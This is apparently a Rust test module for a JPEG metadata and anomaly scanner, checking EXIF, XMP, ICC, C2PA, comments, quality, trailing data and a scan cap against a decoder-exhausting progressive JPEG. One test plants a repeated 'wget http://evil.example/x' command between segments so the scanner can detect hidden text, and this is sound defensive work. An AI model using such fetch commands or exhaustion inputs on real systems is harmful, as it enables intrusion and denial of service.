use super::*;
use crate::scan::entropy;

/// A 16-bit sample is two bytes: it sizes the decode at two bytes a
/// pixel and counts in the statistics by its high byte.
#[test]
fn sixteen_bit_samples_count_by_their_high_byte() {
    assert_eq!(jpeg_decoder::PixelFormat::L16.pixel_bytes(), 2);
    let decoded: Vec<u8> = [0x1234_u16, 0xff00]
        .iter()
        .flat_map(|s| s.to_ne_bytes())
        .collect();
    assert_eq!(
        eight_bit_samples(decoded, jpeg_decoder::PixelFormat::L16),
        [0x12, 0xff]
    );
    assert_eq!(
        eight_bit_samples(vec![1, 2, 3], jpeg_decoder::PixelFormat::RGB24),
        [1, 2, 3]
    );
}

fn build_jpeg(segments: &[(u8, Vec<u8>)]) -> Vec<u8> {
    let mut out = vec![0xFF, 0xD8];
    for (marker, body) in segments {
        out.push(0xFF);
        out.push(*marker);
        let len = (body.len() + 2) as u16;
        out.extend_from_slice(&len.to_be_bytes());
        out.extend_from_slice(body);
    }
    out.extend_from_slice(&[0xFF, 0xD9]);
    out
}

fn run(bytes: &[u8]) -> (Values, Metrics) {
    let mut v = Values::new();
    let mut s = Strings::default();
    let mut m = Metrics::new();
    extract(bytes, &mut v, &mut s, &mut m);
    (v, m)
}

/// A progressive JPEG of a 4096x4096 image whose AC scans each cover
/// every block with two 32767-block end-of-band runs: 25 bytes per scan
/// that the decoder walks 262,144 blocks for.
fn eob_run_scans(scans: usize) -> Vec<u8> {
    let mut out = vec![0xFF, 0xD8];
    let mut segment = |marker: u8, body: &[u8]| {
        out.extend_from_slice(&[0xFF, marker]);
        out.extend_from_slice(&((body.len() + 2) as u16).to_be_bytes());
        out.extend_from_slice(body);
    };
    let mut dqt = vec![0x00];
    dqt.extend([1u8; 64]);
    segment(0xDB, &dqt);
    segment(0xC2, &[8, 0x10, 0x00, 0x10, 0x00, 1, 1, 0x11, 0]);
    // One-symbol Huffman tables: DC category 0, AC EOBRUN of 2^14 + 14 bits.
    let mut dc = vec![0x00, 1];
    dc.extend([0u8; 15]);
    dc.push(0x00);
    segment(0xC4, &dc);
    let mut ac = vec![0x10, 1];
    ac.extend([0u8; 15]);
    ac.push(0xE0);
    segment(0xC4, &ac);
    segment(0xDA, &[1, 1, 0x00, 0, 0, 0x00]);
    out.extend(std::iter::repeat_n(0x00, 262_144 / 8));
    for _ in 0..scans {
        out.extend_from_slice(&[0xFF, 0xDA, 0x00, 0x08, 1, 1, 0x00, 1, 63, 0x00]);
        // `0` then fourteen `1`s is a run of 32767 blocks; eight cover
        // the image. Stuff each 0xFF with a zero byte.
        let bits = "011111111111111".repeat(8);
        let mut bits = bits.into_bytes();
        bits.resize(bits.len().div_ceil(8) * 8, b'1');
        for byte in bits.chunks(8) {
            let b = byte
                .iter()
                .fold(0u8, |acc, &c| (acc << 1) | u8::from(c == b'1'));
            out.push(b);
            if b == 0xFF {
                out.push(0x00);
            }
        }
    }
    out.extend_from_slice(&[0xFF, 0xD9]);
    out
}

/// Thousands of cheap scans over a large image made the pixel decode
/// walk billions of blocks. Past the scan cap only header facts remain.
#[test]
fn many_scans_skip_the_pixel_decode() {
    let (_, m) = run(&eob_run_scans(5_000));
    assert_eq!(m.get("image.width"), Some(4096.0));
    assert!(m.get("image.pixel_entropy").is_none());
    let (_, m) = run(&eob_run_scans(3));
    assert!(m.get("image.pixel_entropy").is_some());
}

#[test]
fn rejects_non_jpeg() {
    let (v, _) = run(b"not a jpeg");
    assert!(v.get("jpeg.exif").is_none());
}

#[test]
fn surfaces_comment() {
    let jpeg = build_jpeg(&[(0xFE, b"hello world".to_vec())]);
    let (v, m) = run(&jpeg);
    assert_eq!(
        v.get("jpeg.comment").and_then(|x| x.as_str()),
        Some("hello world")
    );
    assert_eq!(m.get("jpeg.com_count"), Some(1.0));
}

#[test]
fn short_comment_lengths_are_reported_only_as_segment_headers() {
    for len in [0, 1] {
        let jpeg = [0xFF, 0xD8, 0xFF, 0xFE, 0, len, 0xFF, 0xD9];
        let (values, _) = run(&jpeg);
        let features = values
            .get("jpeg.features")
            .and_then(|v| v.as_array())
            .unwrap();
        assert!(
            features
                .iter()
                .any(|v| v.as_str() == Some("short_comment_length"))
        );
        assert_eq!(
            values.get("media.valid").and_then(|v| v.as_bool()),
            Some(false)
        );
    }
    for jpeg in [
        build_jpeg(&[(0xFE, vec![])]),
        build_jpeg(&[(0xE1, vec![0xFF, 0xFE, 0, 1])]),
    ] {
        let (values, _) = run(&jpeg);
        assert!(
            !values
                .get("jpeg.features")
                .and_then(|v| v.as_array())
                .is_some_and(|a| a.iter().any(|v| v.as_str() == Some("short_comment_length")))
        );
    }
}

#[test]
fn detects_concatenated_jpegs() {
    let data = vec![0xFF, 0xD8, 0xFF, 0xD8, 0xFF, 0xD9];
    let (v, m) = run(&data);
    let feats = v.get("jpeg.features").and_then(|x| x.as_array()).unwrap();
    let names: Vec<&str> = feats.iter().filter_map(|x| x.as_str()).collect();
    assert!(names.contains(&"concatenated_jpegs"));
    assert_eq!(m.get("jpeg.soi_count"), Some(2.0));
}

#[test]
fn parses_exif_make_model_software_le() {
    let mut tiff = Vec::new();
    tiff.extend_from_slice(b"II");
    tiff.extend_from_slice(&0x002Au16.to_le_bytes());
    tiff.extend_from_slice(&8u32.to_le_bytes());
    tiff.extend_from_slice(&3u16.to_le_bytes());
    let mut data_blob: Vec<u8> = Vec::new();
    let strings = [
        (0x010Fu16, "Canon\0"),
        (0x0110, "EOS R5\0"),
        (0x0131, "Adobe LR\0"),
    ];
    let strings_offset_base = 8 + 2 + 12 * strings.len() + 4;
    for (tag, value) in &strings {
        tiff.extend_from_slice(&tag.to_le_bytes());
        tiff.extend_from_slice(&2u16.to_le_bytes());
        tiff.extend_from_slice(&(value.len() as u32).to_le_bytes());
        let offset = (strings_offset_base + data_blob.len()) as u32;
        tiff.extend_from_slice(&offset.to_le_bytes());
        data_blob.extend_from_slice(value.as_bytes());
    }
    tiff.extend_from_slice(&0u32.to_le_bytes());
    tiff.extend(data_blob);

    let mut body = b"Exif\0\0".to_vec();
    body.extend_from_slice(&tiff);
    let jpeg = build_jpeg(&[(0xE1, body)]);

    let (v, _) = run(&jpeg);
    let exif = v.get("jpeg.exif").and_then(|x| x.as_object()).unwrap();
    assert_eq!(exif.get("make").and_then(|x| x.as_str()), Some("Canon"));
    assert_eq!(exif.get("model").and_then(|x| x.as_str()), Some("EOS R5"));
    assert_eq!(
        exif.get("software").and_then(|x| x.as_str()),
        Some("Adobe LR")
    );
    let feats = v.get("jpeg.features").and_then(|x| x.as_array()).unwrap();
    let names: Vec<&str> = feats.iter().filter_map(|x| x.as_str()).collect();
    assert!(names.contains(&"exif"));
}

#[test]
fn detects_icc_profile() {
    // APP2 ICC_PROFILE marker: 12 bytes ICC_PROFILE\0 +
    // chunk seq/total bytes + the 84-byte profile header.
    // Total body must be ≥ 14 + 84 = 98 bytes.
    let mut body = b"ICC_PROFILE\0".to_vec();
    body.extend_from_slice(&[1, 1]); // chunk_seq, chunk_total
    body.extend_from_slice(&[0; 84]); // profile header
    let jpeg = build_jpeg(&[(0xE2, body)]);
    let (v, _) = run(&jpeg);
    let feats = v.get("jpeg.features").and_then(|x| x.as_array()).unwrap();
    let names: Vec<&str> = feats.iter().filter_map(|x| x.as_str()).collect();
    assert!(names.contains(&"icc"));
}

#[test]
fn detects_xmp_packet() {
    let mut body = b"http://ns.adobe.com/xap/1.0/\0".to_vec();
    body.extend_from_slice(b"<?xpacket begin=...?>");
    let jpeg = build_jpeg(&[(0xE1, body)]);
    let (v, _) = run(&jpeg);
    let feats = v.get("jpeg.features").and_then(|x| x.as_array()).unwrap();
    let names: Vec<&str> = feats.iter().filter_map(|x| x.as_str()).collect();
    assert!(names.contains(&"xmp"));
}

#[test]
fn truncated_segment_doesnt_crash() {
    // SOI + an APP1 marker claiming 10000-byte length we don't supply.
    let buf = [0xFF, 0xD8, 0xFF, 0xE1, 0x27, 0x10];
    let (_, _) = run(&buf);
    // No panic, no assertion needed.
}

#[test]
fn comment_bytes_metric_tracks_payload_size() {
    let jpeg = build_jpeg(&[(0xFE, b"hello world".to_vec())]);
    let (_, m) = run(&jpeg);
    assert_eq!(m.get("jpeg.comment_bytes"), Some(11.0));
}

#[test]
fn appended_bytes_metric_tracks_post_eoi_data() {
    let mut jpeg = build_jpeg(&[]);
    jpeg.extend_from_slice(b"hidden payload");
    let (_, m) = run(&jpeg);
    assert_eq!(m.get("jpeg.trailing_bytes"), Some(14.0));
}

#[test]
fn restart_markers_keep_stuffed_bytes_inside_the_scan() {
    for restart in 0xD0..=0xD7 {
        let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xDA, 0, 8, 1, 1, 0, 0, 63, 0];
        jpeg.extend_from_slice(&[
            0x11, 0xFF, restart, 0x22, 0xFF, 0x00, 0xD9, 0x33, 0xFF, 0xD9,
        ]);
        jpeg.extend_from_slice(b"appended bytes");
        let (_, m) = run(&jpeg);
        assert_eq!(m.get("jpeg.trailing_bytes"), Some(14.0));
    }
}

#[test]
fn restarted_scan_without_eoi_does_not_invent_a_trailer() {
    let jpeg = [
        0xFF, 0xD8, 0xFF, 0xDA, 0, 8, 1, 1, 0, 0, 63, 0, 0x11, 0xFF, 0xD3, 0x22, 0xFF, 0x00, 0xD9,
        0x33,
    ];
    let (_, m) = run(&jpeg);
    assert_eq!(m.get("jpeg.trailing_bytes"), Some(0.0));
}

#[test]
fn restarted_scan_can_continue_into_another_scan() {
    let mut jpeg = vec![0xFF, 0xD8];
    for restart in [0xD0, 0xD7] {
        jpeg.extend_from_slice(&[0xFF, 0xDA, 0, 8, 1, 1, 0, 0, 63, 0]);
        jpeg.extend_from_slice(&[0x11, 0xFF, restart, 0xFF, 0x00, 0x22]);
    }
    jpeg.extend_from_slice(&[0xFF, 0xD9]);
    let (_, m) = run(&jpeg);
    assert_eq!(m.get("jpeg.trailing_bytes"), Some(0.0));
    assert_eq!(m.get("jpeg.segment_count"), Some(3.0));
}

#[test]
fn exif_size_metric_tracks_app1_payload() {
    // APP1 segment with EXIF prefix — exif_size = payload length.
    let mut body = b"Exif\0\0".to_vec();
    body.extend_from_slice(&[0u8; 20]);
    let jpeg = build_jpeg(&[(0xE1, body)]);
    let (_, m) = run(&jpeg);
    // payload = "Exif\0\0" (6) + 20 zeros = 26.
    assert_eq!(m.get("jpeg.app1_bytes"), Some(26.0));
}

/// `file.entropy` comes from the generic pass that runs ahead of every
/// extractor, not from the JPEG extractor; the full pipeline reports it,
/// decodable or not.
#[test]
fn file_entropy_comes_from_the_generic_pass() {
    let jpeg = build_jpeg(&[(0xFE, b"hello".to_vec())]);
    let (_, m) = run(&jpeg);
    assert!(m.get("file.entropy").is_none());

    // Bytes that pass the SOI check but aren't decodable.
    for bytes in [jpeg, vec![0xFF, 0xD8, 0xFF, 0xD9]] {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new("x.jpg"))
            .open(&bytes);
        assert_eq!(parsed.fileid().file_type(), crate::FileType::Jpeg);
        let h = parsed.metrics().get("file.entropy").unwrap();
        assert!((h - entropy::shannon(&bytes)).abs() < 1e-9);
    }
}

#[test]
fn detects_photoshop_irb_with_iptc() {
    let mut body = b"Photoshop 3.0\0".to_vec();
    // Resource 0x0404, unnamed, holding one IIM dataset: a 2:05 title.
    body.extend_from_slice(b"8BIM\x04\x04\0\0\0\0\0\x0a");
    body.extend_from_slice(b"\x1c\x02\x05\0\x05Title");
    let jpeg = build_jpeg(&[(0xED, body)]);
    let (v, _) = run(&jpeg);
    let feats = v.get("jpeg.features").and_then(|x| x.as_array()).unwrap();
    let names: Vec<&str> = feats.iter().filter_map(|x| x.as_str()).collect();
    assert!(names.contains(&"photoshop_irb"));
    assert!(names.contains(&"iptc"));
}

/// Photoshop writes resource blocks into images that hold no IPTC record: a
/// resolution (0x03ED) and a caption digest (0x0425) are not one.
#[test]
fn photoshop_resources_alone_are_not_iptc() {
    let mut body = b"Photoshop 3.0\0".to_vec();
    body.extend_from_slice(b"8BIM\x03\xed\0\0\0\0\0\x10\0\x48\0\0\0\x01\0\x01");
    body.extend_from_slice(b"\0\x48\0\0\0\x01\0\x01");
    body.extend_from_slice(b"8BIM\x04\x25\0\0\0\0\0\x10");
    body.extend_from_slice(&[0xd4; 16]);
    let (v, m) = run(&build_jpeg(&[(0xED, body)]));
    assert_eq!(features(&v), ["photoshop_irb"]);
    assert_eq!(m.get("jpeg.iptc_bytes"), Some(0.0));
}

#[test]
fn oversized_encoded_metadata_segment_is_flagged_without_affecting_wrapped_text() {
    let payload: Vec<u8> = b"xK9mP2qR7vW4nB8z!@#$"
        .iter()
        .copied()
        .cycle()
        .take(20_480)
        .collect();

    // Unbroken 20 KiB blob inside COM (0xFE) and custom APP12 (0xEC) both flag.
    for marker in [0xFEu8, 0xECu8] {
        let jpeg = build_jpeg(&[(marker, payload.clone())]);
        let (v, m) = run(&jpeg);
        assert_eq!(m.get("jpeg.trailing_bytes"), Some(0.0));
        assert!(
            m.get("media.metadata_longest_text_run_bytes")
                .unwrap_or(0.0)
                >= 20_480.0,
            "marker {marker:#x}: expected freeform_max_token_bytes >= 20480"
        );
        let feats = v.get("jpeg.features").and_then(|x| x.as_array()).unwrap();
        let names: Vec<&str> = feats.iter().filter_map(|x| x.as_str()).collect();
        assert!(
            names.contains(&"encoded_metadata_segment"),
            "marker {marker:#x}: expected encoded_metadata_segment in {names:?}"
        );
    }

    // Wrapped prose comment of the same size must NOT flag.
    let prose: Vec<u8> = b"ordinary comment text with spaces between words\n"
        .iter()
        .copied()
        .cycle()
        .take(20_480)
        .collect();
    let jpeg_prose = build_jpeg(&[(0xFE, prose)]);
    let (v, m) = run(&jpeg_prose);
    assert!(
        m.get("media.metadata_longest_text_run_bytes")
            .unwrap_or(9999.0)
            < 100.0
    );
    let feats: Vec<&str> = v
        .get("jpeg.features")
        .and_then(|x| x.as_array())
        .map(|a| a.iter().filter_map(|x| x.as_str()).collect())
        .unwrap_or_default();
    assert!(!feats.contains(&"encoded_metadata_segment"));

    // XMP packet carrying an embedded thumbnail (<xmpGImg:image>) must NOT flag.
    let mut xmp = b"http://ns.adobe.com/xap/1.0/\0<xmpGImg:image>".to_vec();
    xmp.extend_from_slice(&payload);
    xmp.extend_from_slice(b"</xmpGImg:image>");
    let jpeg_xmp = build_jpeg(&[(0xE1, xmp)]);
    let (v, _) = run(&jpeg_xmp);
    let feats: Vec<&str> = v
        .get("jpeg.features")
        .and_then(|x| x.as_array())
        .map(|a| a.iter().filter_map(|x| x.as_str()).collect())
        .unwrap_or_default();
    assert!(feats.contains(&"xmp"));
    assert!(!feats.contains(&"encoded_metadata_segment"));
}

fn features(values: &Values) -> Vec<&str> {
    values
        .get("jpeg.features")
        .and_then(|x| x.as_array())
        .map(|a| a.iter().filter_map(|x| x.as_str()).collect())
        .unwrap_or_default()
}

/// A scan header and a few entropy-coded bytes, for a stream that only has to
/// be walked.
fn with_scan(segments: &[(u8, Vec<u8>)], coded: &[u8]) -> Vec<u8> {
    let mut jpeg = build_jpeg(segments);
    jpeg.truncate(jpeg.len() - 2);
    jpeg.extend([0xFF, 0xDA, 0, 8, 1, 1, 0, 0, 63, 0]);
    jpeg.extend_from_slice(coded);
    jpeg.extend([0xFF, 0xD9]);
    jpeg
}

fn sof(marker: u8, factors: [u8; 3]) -> (u8, Vec<u8>) {
    let [y, cb, cr] = factors;
    (
        marker,
        vec![8, 0, 32, 0, 64, 3, 1, y, 0, 2, cb, 1, 3, cr, 1],
    )
}

#[test]
fn frame_header_is_reported() {
    for (marker, factors, process, subsampling) in [
        (0xC0, [0x11, 0x11, 0x11], "baseline", "4:4:4"),
        (0xC2, [0x22, 0x11, 0x11], "progressive", "4:2:0"),
        (0xC1, [0x21, 0x11, 0x11], "extended", "4:2:2"),
        (0xC9, [0x22, 0x21, 0x21], "extended_arithmetic", "4:4:0"),
        (0xC3, [0x21, 0x11, 0x12], "lossless", "2x1,1x1,1x2"),
    ] {
        let (v, m) = run(&with_scan(&[sof(marker, factors)], &[0x55; 64]));
        assert_eq!(
            v.get("jpeg.frame"),
            Some(&json!({
                "process": process, "precision": 8, "width": 64, "height": 32,
                "components": 3, "subsampling": subsampling,
            }))
        );
        assert_eq!(m.get("image.width"), Some(64.0));
        assert_eq!(m.get("image.height"), Some(32.0));
        assert_eq!(m.get("image.bit_depth"), Some(8.0));
        assert_eq!(m.get("jpeg.scan_count"), Some(1.0));
        assert_eq!(m.get("jpeg.scan_bytes"), Some(64.0));
        assert_eq!(m.get("jpeg.bits_per_pixel"), Some(0.25));
        // The scan is not a real one, and the reason is on record.
        assert!(v.get("jpeg.limits").is_some());
    }
}

/// Zero sampling factors divide nothing.
#[test]
fn zero_sampling_factors_are_harmless() {
    let (v, _) = run(&with_scan(&[sof(0xC0, [0x22, 0x00, 0x00])], &[0; 8]));
    assert!(v.get("jpeg.frame").unwrap().get("subsampling").is_none());
}

#[test]
fn quality_is_recovered_from_the_luminance_table() {
    let scaled = |scale: u16| -> Vec<u8> {
        LUMINANCE
            .iter()
            .map(|&base| ((base * scale + 50) / 100).clamp(1, 255) as u8)
            .collect()
    };
    for (scale, quality) in [(20, 90.0), (50, 75.0), (100, 50.0), (200, 25.0), (0, 100.0)] {
        // Chroma first: the luminance table is the one numbered zero.
        let mut body = vec![1u8];
        body.extend([99u8; 64]);
        body.push(0);
        body.extend(scaled(scale));
        let (v, m) = run(&build_jpeg(&[(0xDB, body)]));
        assert_eq!(m.get("jpeg.quality"), Some(quality));
        assert!(!features(&v).contains(&"custom_quantization"));
    }
    let mut sixteen_bit = vec![0x10u8];
    sixteen_bit.extend(scaled(50).iter().flat_map(|&step| [0, step]));
    let (_, m) = run(&build_jpeg(&[(0xDB, sixteen_bit)]));
    assert_eq!(m.get("jpeg.quality"), Some(75.0));
    let (v, m) = run(&build_jpeg(&[(0xDB, [vec![0u8], vec![7; 64]].concat())]));
    assert!(m.get("jpeg.quality").is_some());
    assert!(features(&v).contains(&"custom_quantization"));
    let (_, m) = run(&build_jpeg(&[(0xDB, vec![0, 1, 2])]));
    assert!(m.get("jpeg.quality").is_none());
}

/// A JPEG joined after the end of another is counted; marker bytes that do
/// not form an image are not.
#[test]
fn appended_images_are_counted_whole() {
    let image = with_scan(&[(0xFE, b"second".to_vec())], &[1, 2, 3]);
    let first = with_scan(&[], &[9; 20]);
    let mut joined = first.clone();
    joined.extend(b"junk \xff\xd8\xff\xd9 junk");
    joined.extend(&image);
    joined.extend(&image);
    let (v, m) = run(&joined);
    assert_eq!(m.get("jpeg.appended_image_count"), Some(2.0));
    assert_eq!(
        m.get("jpeg.appended_image_bytes"),
        Some(2.0 * image.len() as f64)
    );
    assert_eq!(m.get("jpeg.soi_count"), Some(3.0));
    assert_eq!(
        m.get("jpeg.trailing_bytes"),
        Some((joined.len() - first.len()) as f64)
    );
    assert!(features(&v).contains(&"concatenated_jpegs"));
    let (v, m) = run(&first);
    assert_eq!(m.get("jpeg.appended_image_count"), Some(0.0));
    assert!(features(&v).is_empty());
}

/// Decoders skip bytes between segments, so nobody sees what is there.
#[test]
fn bytes_between_segments_are_a_hole() {
    let mut jpeg = vec![0xFF, 0xD8];
    jpeg.extend(b"wget http://evil.example/x; ".repeat(20));
    jpeg.extend(&build_jpeg(&[(0xFE, b"hello".to_vec())])[2..]);
    let (v, m) = run(&jpeg);
    assert!(m.get("media.gap_bytes").unwrap() >= 500.0);
    assert_eq!(v.get("media.hidden_content_kinds"), Some(&json!(["text"])));
    assert_eq!(v.get("media.valid"), Some(&json!(false)));
    // Any number of 0xFF may pad the space before a marker.
    let mut filled = vec![0xFF, 0xD8];
    filled.extend([0xFF; 300]);
    filled.extend(&build_jpeg(&[(0xFE, b"hello".to_vec())])[2..]);
    let (_, m) = run(&filled);
    assert_eq!(m.get("media.gap_bytes"), Some(0.0));
}

#[test]
fn every_comment_is_kept_whatever_its_encoding() {
    let jpeg = build_jpeg(&[
        (0xFE, b"caf\xe9 first".to_vec()),
        (0xFE, b"second".to_vec()),
    ]);
    let (v, _) = run(&jpeg);
    assert_eq!(v.get("jpeg.comment"), Some(&json!("second")));
    assert_eq!(
        v.get("jpeg.comments"),
        Some(&json!(["caf\u{e9} first", "second"]))
    );
    let many: Vec<(u8, Vec<u8>)> = (0..300)
        .map(|n| (0xFE, format!("comment {n}").into_bytes()))
        .collect();
    let (v, m) = run(&build_jpeg(&many));
    assert_eq!(m.get("jpeg.com_count"), Some(300.0));
    assert_eq!(v.get("jpeg.comment"), Some(&json!("comment 299")));
    let listed = v.get("jpeg.comments").and_then(|x| x.as_array()).unwrap();
    assert_eq!(listed.len(), MAX_LISTED_COMMENTS);
    assert!(
        v.get("jpeg.limits")
            .unwrap()
            .to_string()
            .contains("comment-list")
    );
}

/// Each kind of metadata is totalled by itself; `exif_size` is all of APP1.
#[test]
fn metadata_sizes_are_kept_apart() {
    let exif = [b"Exif\0\0".as_slice(), &[0; 20]].concat();
    let xmp = [b"http://ns.adobe.com/xap/1.0/\0".as_slice(), &[b' '; 71]].concat();
    let extended = [
        b"http://ns.adobe.com/xmp/extension/\0".as_slice(),
        &[b'x'; 65],
    ]
    .concat();
    let icc = [b"ICC_PROFILE\0\x01\x01".as_slice(), &[0; 128]].concat();
    let mut irb = b"Photoshop 3.0\0".to_vec();
    irb.extend(b"8BIM\x03\xed\0\0\0\0\0\x03abc\0");
    irb.extend(b"8BIM\x04\x04\x04name\0\0\0\0\x05hello\0");
    let (v, m) = run(&build_jpeg(&[
        (0xE1, exif),
        (0xE1, xmp),
        (0xE1, extended),
        (0xE2, icc),
        (0xE2, b"MPF\0II".to_vec()),
        (0xED, irb),
        (0xDD, vec![0, 16]),
    ]));
    assert_eq!(m.get("jpeg.exif_bytes"), Some(26.0));
    assert_eq!(m.get("jpeg.xmp_bytes"), Some(200.0));
    assert_eq!(m.get("jpeg.app1_bytes"), Some(226.0));
    assert_eq!(m.get("jpeg.icc_bytes"), Some(128.0));
    assert_eq!(m.get("jpeg.iptc_bytes"), Some(5.0));
    assert_eq!(m.get("jpeg.restart_interval"), Some(16.0));
    assert!(m.get("jpeg.app_bytes").unwrap() > 400.0);
    assert!(features(&v).contains(&"mpf"));
}

/// Viewers show an image that lost its last two bytes, and so do its
/// statistics.
#[test]
fn a_missing_end_marker_does_not_cost_the_statistics() {
    let whole = eob_run_scans(1);
    let (_, expected) = run(&whole);
    let (v, m) = run(&whole[..whole.len() - 2]);
    assert!(features(&v).contains(&"missing_eoi"));
    assert!(m.get("image.pixel_entropy").is_some());
    assert_eq!(
        m.get("image.pixel_entropy"),
        expected.get("image.pixel_entropy")
    );
}

/// Full ink is dark and no ink is paper, whichever way the file stores it.
#[test]
fn cmyk_converts_to_what_is_printed() {
    let ink = [255, 0, 0, 0, 0, 0, 0, 255, 0, 0, 0, 0];
    assert_eq!(
        cmyk_to_rgb(&ink, true),
        [0, 255, 255, 0, 0, 0, 255, 255, 255]
    );
    assert_eq!(
        cmyk_to_rgb(&ink.map(|v| 255 - v), false),
        cmyk_to_rgb(&ink, true)
    );
}

/// The start of a C2PA manifest store: its superbox and description box.
fn c2pa_store() -> Vec<u8> {
    let mut store = b"\0\0\0\x26jumb\0\0\0\x1ejumdc2pa".to_vec();
    store.extend([0, 0x11, 0, 0x10, 0x80, 0, 0, 0xAA, 0, 0x38, 0x9B, 0x71]);
    store.extend(b"\x03c2pa\0");
    store
}

/// A store too long for one segment goes on in the next, under the same box
/// number. Other boxes are not part of it.
#[test]
fn a_manifest_store_is_measured_across_its_segments() {
    let part = |number: u8, sequence: u8, jumbf: &[u8]| {
        let head = [b'J', b'P', 0, number, 0, 0, 0, sequence];
        (0xEB, [&head, jumbf].concat())
    };
    let store = c2pa_store();
    let (first, second) = (
        part(1, 1, &store),
        part(1, 2, &[&store[..8], b"rest"].concat()),
    );
    let expected = (first.1.len() + second.1.len()) as f64;
    let other = part(2, 1, b"\0\0\0\x0cjumbabcd");
    let (v, m) = run(&build_jpeg(&[first, other.clone(), second]));
    assert_eq!(v.get("jpeg.features"), Some(&json!(["c2pa"])));
    assert_eq!(m.get("jpeg.c2pa_bytes"), Some(expected));

    let (v, m) = run(&build_jpeg(&[other, (0xEB, b"JP".to_vec())]));
    assert!(v.get("jpeg.features").is_none());
    assert_eq!(m.get("jpeg.c2pa_bytes"), Some(0.0));
}
